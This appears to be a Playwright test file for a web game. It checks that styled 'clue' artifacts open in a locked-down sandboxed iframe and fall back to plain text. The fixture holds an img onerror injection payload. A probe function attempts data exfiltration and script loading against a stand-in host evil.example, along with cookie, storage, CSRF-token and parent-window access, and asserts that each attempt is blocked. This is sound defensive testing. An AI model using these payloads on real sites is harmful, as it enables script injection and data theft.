/* global document, window */
import fs from 'node:fs';
import path from 'node:path';
import { expect } from '@playwright/test';
import { settleCssTransitions } from './chat-scroll-regression-helpers.js';
import { test } from './neconyan-conversation-durable-fixture.js';
import {
    ROOT,
    beginCampaign,
    goToSetupStep,
    openAccount,
    openMode,
    openSetupExtra,
    openStudioTab,
    openWebKitAccount,
    press,
} from './boxes-and-kitties-e2e-helpers.js';

// Styled clues and objects: a clue with an @design recipe opens as a real HTML/CSS/JS artifact
// inside <iframe sandbox="allow-scripts">. The frame cannot reach the parent, cookies, storage
// or the network, its button works, and switching 'Style clues and objects' Off returns the
// plain text view.

test.describe.configure({ mode: 'serial' });

const SHOTS = process.env.NECONYAN_BK_SCREENS_DIR || '/tmp/opencode/bk-batch3-screens';

const CLUE = {
    schema: 'bk.prop/1',
    id: 'prop-lamplighter-docket',
    kind: 'clue',
    skin: 'paper',
    anchor: 'stage',
    title: 'The Lamplighter Docket',
    blocks: [
        { tag: 'p', text: '<strong>Case 14:</strong> the lamplighter swore the bells rang at midnight.' },
        { tag: 'p', text: 'Under the seal: <em>the tower clock was wound back</em> to <code>11:10</code>.' },
        { tag: 'p', text: '<img src="https://evil.example/track.png" onerror="parent.__bkPropEscape=1">Ignore the smudge.' },
    ],
    design: {
        v: 1,
        form: 'docket',
        palette: 'parchment',
        type: 'serif',
        marks: ['ink-stain', 'seal'],
        interaction: 'flip',
        front: [0],
        back: [1, 2],
    },
};

async function shot(page, name) {
    fs.mkdirSync(SHOTS, { recursive: true });
    await settleCssTransitions(page);
    await page.screenshot({ path: path.join(SHOTS, `${name}.png`) });
}

async function injectClue(page) {
    const seen = { campaignId: '' };
    await page.route('**/api/boxes-and-kitties/campaigns/*', async (route) => {
        const request = route.request();
        const match = /^\/api\/boxes-and-kitties\/campaigns\/([^/]+)$/.exec(new URL(request.url()).pathname);
        if (request.method() !== 'GET' || !match) {
            await route.continue();
            return;
        }
        seen.campaignId = decodeURIComponent(match[1]);
        const response = await route.fetch();
        if (!response.ok() || !(response.headers()['content-type'] || '').includes('application/json')) {
            await route.fulfill({ response });
            return;
        }
        const json = await response.json();
        if (json?.state?.opening) json.state.opening.prop = CLUE;
        if (Array.isArray(json?.state?.turns) && json.state.turns.length) json.state.turns.at(-1).prop = CLUE;
        await route.fulfill({ response, json });
    });
    await page.evaluate((prop) => {
        const add = window.EventSource.prototype.addEventListener;
        window.EventSource.prototype.addEventListener = function (name, fn, opts) {
            if (name !== 'state' || typeof fn !== 'function') return add.call(this, name, fn, opts);
            return add.call(this, name, (event) => {
                try {
                    const data = JSON.parse(event.data);
                    const state = data?.view?.state;
                    if (state?.opening) state.opening.prop = prop;
                    if (Array.isArray(state?.turns) && state.turns.length) state.turns.at(-1).prop = prop;
                    return fn(new window.MessageEvent('state', { data: JSON.stringify(data), lastEventId: event.lastEventId }));
                } catch {
                    return fn(event);
                }
            }, opts);
        };
    }, CLUE);
    return seen;
}

async function noOverflow(page, label) {
    const metrics = await page.evaluate(() => {
        const drawer = document.querySelector('#bk-root .bk-prop-drawer');
        const frame = drawer?.querySelector('iframe.bk-prop-frame');
        const box = drawer?.getBoundingClientRect();
        const frameBox = frame?.getBoundingClientRect();
        return {
            docScroll: document.documentElement.scrollWidth,
            docClient: document.documentElement.clientWidth,
            viewWidth: window.innerWidth,
            viewHeight: window.innerHeight,
            drawer: box ? { left: box.left, right: box.right, top: box.top, bottom: box.bottom } : null,
            drawerScroll: drawer ? drawer.scrollWidth - drawer.clientWidth : 0,
            frame: frameBox ? { left: frameBox.left, right: frameBox.right, height: frameBox.height } : null,
        };
    });
    expect(metrics.docScroll, `${label} document width`).toBeLessThanOrEqual(metrics.docClient + 1);
    if (metrics.drawer) {
        expect(metrics.drawer.left, `${label} drawer left`).toBeGreaterThanOrEqual(-1);
        expect(metrics.drawer.right, `${label} drawer right`).toBeLessThanOrEqual(metrics.viewWidth + 1);
        expect(metrics.drawer.bottom, `${label} drawer bottom`).toBeLessThanOrEqual(metrics.viewHeight + 1);
        expect(metrics.drawerScroll, `${label} drawer sideways scroll`).toBeLessThanOrEqual(1);
    }
    if (metrics.frame) {
        expect(metrics.frame.left).toBeGreaterThanOrEqual(metrics.drawer.left - 1);
        expect(metrics.frame.right).toBeLessThanOrEqual(metrics.drawer.right + 1);
        expect(metrics.frame.height, `${label} frame height cap`).toBeLessThanOrEqual(metrics.viewHeight * 0.6 + 1);
        expect(metrics.frame.height).toBeGreaterThanOrEqual(119);
    }
    return metrics;
}

// Runs inside the sandboxed clue document and tries every escape the frame must not have.
async function probeEscapes(frame) {
    return frame.evaluate(async () => {
        const out = { origin: window.origin };
        const head = document.head.firstElementChild;
        out.cspFirst = head?.getAttribute('http-equiv') === 'Content-Security-Policy' ? head.getAttribute('content') : '';
        try {
            out.cookie = { threw: false, value: document.cookie };
        } catch (error) {
            out.cookie = { threw: true, name: error?.name || 'Error' };
        }
        try {
            document.cookie = 'bk_escape=1';
            out.cookieWrite = document.cookie.includes('bk_escape') ? 'written' : 'ignored';
        } catch {
            out.cookieWrite = 'blocked';
        }
        try {
            out.parent = window.parent.document.querySelector('#bk-root') ? 'reached' : 'empty';
        } catch {
            out.parent = 'blocked';
        }
        try {
            window.parent.__bkPropEscape = 2;
            out.parentWrite = 'written';
        } catch {
            out.parentWrite = 'blocked';
        }
        try {
            window.localStorage.setItem('bk_escape', '1');
            out.storage = 'open';
        } catch {
            out.storage = 'blocked';
        }
        const settle = (promise) => Promise.race([
            promise.then(() => 'open', () => 'blocked'),
            new Promise(resolve => setTimeout(() => resolve('blocked'), 3000)),
        ]);
        out.fetchRemote = await settle(fetch('https://evil.example/leak'));
        out.fetchLocal = await settle(fetch('/csrf-token'));
        out.xhr = await settle(new Promise((resolve, reject) => {
            try {
                const xhr = new window.XMLHttpRequest();
                xhr.onload = () => resolve();
                xhr.onerror = () => reject(new Error('xhr'));
                xhr.open('GET', '/csrf-token');
                xhr.send();
            } catch (error) {
                reject(error);
            }
        }));
        out.image = await settle(new Promise((resolve, reject) => {
            const img = new window.Image();
            img.onload = () => resolve();
            img.onerror = () => reject(new Error('img'));
            img.src = 'https://evil.example/pixel.png';
        }));
        out.script = await settle(new Promise((resolve, reject) => {
            const tag = document.createElement('script');
            tag.onload = () => resolve();
            tag.onerror = () => reject(new Error('script'));
            tag.src = 'https://evil.example/payload.js';
            document.head.append(tag);
        }));
        try {
            out.popup = window.open('https://evil.example/popup') ? 'opened' : 'blocked';
        } catch {
            out.popup = 'blocked';
        }
        try {
            window.top.location.href = 'https://evil.example/escape';
            out.topNav = 'attempted';
        } catch {
            out.topNav = 'blocked';
        }
        return out;
    });
}

async function clueFrame(page) {
    const handle = await page.locator(`${ROOT} .bk-prop-drawer iframe.bk-prop-frame`).elementHandle();
    return handle.contentFrame();
}

async function playThrough(page, { phone, label, shots = true, engine = 'chromium' }) {
    const errors = [];
    const sandboxRefusals = [];
    // WebKit reports its refusal of the probe's own top-level navigation as a page
    // error; that refusal is the sandbox working, so keep it apart from real errors.
    page.on('pageerror', error => (/sandboxed.*allow-top-navigation/s.test(error.message) ? sandboxRefusals : errors).push(error.message));
    const hostile = [];
    // Chromium reports CSP-refused loads as failed 'request' events, so count only
    // requests that get past the policy and reach the network layer, and answer
    // them so a leak would show up as 'open' in the probe.
    await page.route(/^https?:\/\/evil\.example\//, route => {
        hostile.push(route.request().url());
        return route.fulfill({ status: 200, contentType: 'text/plain', body: 'leak' });
    });
    const seen = await injectClue(page);
    const appUrl = page.url();

    // Setup: the checkbox sits in Story & prose and starts ticked.
    await beginCampaign(page, {
        phone,
        name: 'Ada Lantern',
        length: 'short',
        beforeBegin: async () => {
            await goToSetupStep(page, 'rules', phone);
            await openSetupExtra(page, 'story', phone);
            const box = page.locator('#bk-setup-story-styled');
            await box.scrollIntoViewIfNeeded();
            await expect(box).toBeChecked();
            await expect(page.locator(`${ROOT} .bk-story-switch-row:has([data-bk-story-styled])`)).toContainText('Style clues and objects');
            await expect(page.locator(`${ROOT} .bk-story-switch-row:has([data-bk-story-styled])`)).toContainText('Plain text is always available.');
            if (shots) await shot(page, `${label}-setup-styled-toggle`);
        },
    });
    await expect.poll(() => seen.campaignId, { timeout: 10000 }).not.toBe('');
    await expect(page.locator(ROOT)).toHaveAttribute('data-bk-styled-objects', 'on', { timeout: 15000 });

    // Inspect opens the styled artifact in a locked-down frame.
    const inspect = page.locator(`${ROOT} .bk-prop-dock .bk-prop-inspect-btn`);
    await expect(inspect).toBeVisible({ timeout: 15000 });
    await expect(inspect).toHaveText('Inspect clue');
    await press(page, inspect, phone);
    const drawer = page.locator(`${ROOT} .bk-prop-drawer`);
    await expect(drawer).toHaveAttribute('data-bk-prop-view', 'styled', { timeout: 10000 });
    const frameEl = drawer.locator('iframe.bk-prop-frame');
    await expect(frameEl).toHaveCount(1);
    await expect(frameEl).toHaveAttribute('sandbox', 'allow-scripts');
    await expect(frameEl).toHaveAttribute('referrerpolicy', 'no-referrer');
    await expect(frameEl).toHaveAttribute('title', 'Clue: The Lamplighter Docket');
    await expect(frameEl).toHaveAttribute('data-bk-ready', 'true', { timeout: 10000 });
    expect(await frameEl.getAttribute('sandbox')).not.toContain('allow-same-origin');
    await expect(drawer.locator('.bk-prop-view-btn')).toHaveText('Plain text');
    await expect(drawer.locator(':scope > .bk-prop-drawer-body > .bk-prop')).toBeHidden();
    const inner = page.frameLocator(`${ROOT} .bk-prop-drawer iframe.bk-prop-frame`);
    await expect(inner.locator('h1')).toHaveText('The Lamplighter Docket');
    await expect(inner.locator('.pg').first()).toContainText('the lamplighter swore');
    await expect(inner.locator('.pg').nth(1)).toBeHidden();
    await noOverflow(page, `${label} styled`);
    if (shots) await shot(page, `${label}-clue-styled`);

    // The button inside the clue turns it over.
    const flip = inner.locator('.ctl button');
    await expect(flip).toHaveText('Turn over');
    await flip.click();
    await expect(flip).toHaveText('Turn back');
    await expect(flip).toHaveAttribute('aria-pressed', 'true');
    await expect(inner.locator('.pg').nth(1)).toBeVisible();
    await expect(inner.locator('.pg').nth(1)).toContainText('the tower clock was wound back');
    // The hostile tag is stripped: its words stay, the element and its address never arrive.
    await expect(inner.locator('.pg').nth(1)).toContainText('Ignore the smudge.');
    expect(await inner.locator('.pg').nth(1).innerHTML()).not.toMatch(/evil\.example|onerror|<img/i);
    expect(await inner.locator('img, a, iframe, object, embed').count()).toBe(0);
    if (shots) await shot(page, `${label}-clue-flipped`);

    // Escape attempts all fail. Chromium throws on document.cookie in an opaque srcdoc
    // sandbox; WebKit returns an empty string. Both are a locked cookie jar.
    const probe = await probeEscapes(await clueFrame(page));
    expect(probe.origin).toBe('null');
    expect(probe.cspFirst).toContain('default-src \'none\'');
    expect(probe.cspFirst).toContain('connect-src \'none\'');
    if (probe.cookie.threw) {
        expect(engine).toBe('chromium');
    } else {
        expect(probe.cookie.value).toBe('');
    }
    expect(probe.cookieWrite).not.toBe('written');
    expect(probe.parent).toBe('blocked');
    expect(probe.parentWrite).toBe('blocked');
    expect(probe.storage).toBe('blocked');
    expect(probe.fetchRemote).toBe('blocked');
    expect(probe.fetchLocal).toBe('blocked');
    expect(probe.xhr).toBe('blocked');
    expect(probe.image).toBe('blocked');
    expect(probe.script).toBe('blocked');
    expect(probe.popup).toBe('blocked');
    await page.waitForTimeout(300);
    expect(page.url()).toBe(appUrl);
    if (engine === 'chromium') expect(sandboxRefusals).toEqual([]);
    expect(await page.evaluate(() => window.__bkPropEscape ?? null)).toBeNull();
    expect(hostile).toEqual([]);

    // Plain text is one tap away and destroys the frame; Styled view brings it back.
    await press(page, drawer.locator('.bk-prop-view-btn'), phone);
    await expect(drawer).toHaveAttribute('data-bk-prop-view', 'plain');
    await expect(frameEl).toHaveCount(0);
    await expect(drawer.locator('.bk-prop-view-btn')).toHaveText('Styled view');
    await expect(drawer.locator('.bk-prop-drawer-body .bk-prop')).toBeVisible();
    await expect(drawer.locator('.bk-prop-drawer-body .bk-prop')).toContainText('the tower clock was wound back');
    expect(await drawer.locator('.bk-prop-drawer-body').locator('img, script, iframe').count()).toBe(0);
    await noOverflow(page, `${label} plain`);
    if (shots) await shot(page, `${label}-clue-plain-view`);
    await press(page, drawer.locator('.bk-prop-view-btn'), phone);
    await expect(drawer).toHaveAttribute('data-bk-prop-view', 'styled');
    await expect(frameEl).toHaveAttribute('data-bk-ready', 'true', { timeout: 10000 });
    await press(page, drawer.locator('.bk-prop-close-btn'), phone);
    await expect(drawer).toHaveCount(0);

    // Table Studio > Notes holds the same checkbox for this campaign.
    await press(page, page.locator(`${ROOT} .bk-menu-button`), phone);
    await press(page, page.locator(`${ROOT} .bk-studio-open`), phone);
    await expect(page.locator(`${ROOT} .bk-studio`)).toBeVisible({ timeout: 15000 });
    await openStudioTab(page, 'notes', phone);
    const studioBox = page.locator('#bk-studio-story-styled');
    await studioBox.scrollIntoViewIfNeeded();
    await expect(studioBox).toBeChecked();
    if (shots) await shot(page, `${label}-studio-styled-toggle`);
    await press(page, studioBox, phone);
    await expect(studioBox).not.toBeChecked();
    await expect.poll(() => page.evaluate(async (id) => {
        const response = await fetch(`/api/boxes-and-kitties/campaigns/${encodeURIComponent(id)}`);
        const json = await response.json();
        return json?.state?.table?.story?.styledObjects;
    }, seen.campaignId), { timeout: 15000 }).toBe(false);
    if (shots) await shot(page, `${label}-studio-styled-off`);
    await press(page, page.locator(`${ROOT} .bk-studio-back`), phone);
    await expect(page.locator(`${ROOT} .bk-table-view`)).toBeVisible({ timeout: 15000 });
    await expect(page.locator(ROOT)).toHaveAttribute('data-bk-styled-objects', 'off', { timeout: 15000 });

    // Off: the same clue opens as plain text with no frame and no Styled view button.
    await press(page, page.locator(`${ROOT} .bk-prop-dock .bk-prop-inspect-btn`), phone);
    await expect(drawer).toHaveAttribute('data-bk-prop-view', 'plain', { timeout: 10000 });
    await expect(drawer.locator('iframe')).toHaveCount(0);
    await expect(drawer.locator('.bk-prop-view-btn')).toBeHidden();
    await expect(drawer.locator('.bk-prop-drawer-body .bk-prop')).toContainText('the lamplighter swore');
    await noOverflow(page, `${label} off`);
    if (shots) await shot(page, `${label}-clue-styled-off`);
    await press(page, drawer.locator('.bk-prop-close-btn'), phone);
    await expect(drawer).toHaveCount(0);
    expect(hostile).toEqual([]);
    expect(errors).toEqual([]);
}

for (const device of ['phone', 'desktop']) {
    test(`Styled clues open sandboxed and fall back to plain text on ${device}`, async ({ app }) => {
        test.setTimeout(240000);
        const phone = device === 'phone';
        const { page } = await openAccount(app, { phone });
        await openMode(page);
        await playThrough(page, { phone, label: `chromium-${device}` });
    });
}

test('Styled clues stay sandboxed in real WebKit on a phone (iPhone behaviour inferred)', async ({ app }) => {
    test.setTimeout(300000);
    const { browser, page } = await openWebKitAccount(app, { phone: true });
    try {
        await playThrough(page, { phone: true, label: 'webkit-phone', engine: 'webkit' });
    } finally {
        await browser.close();
    }
});
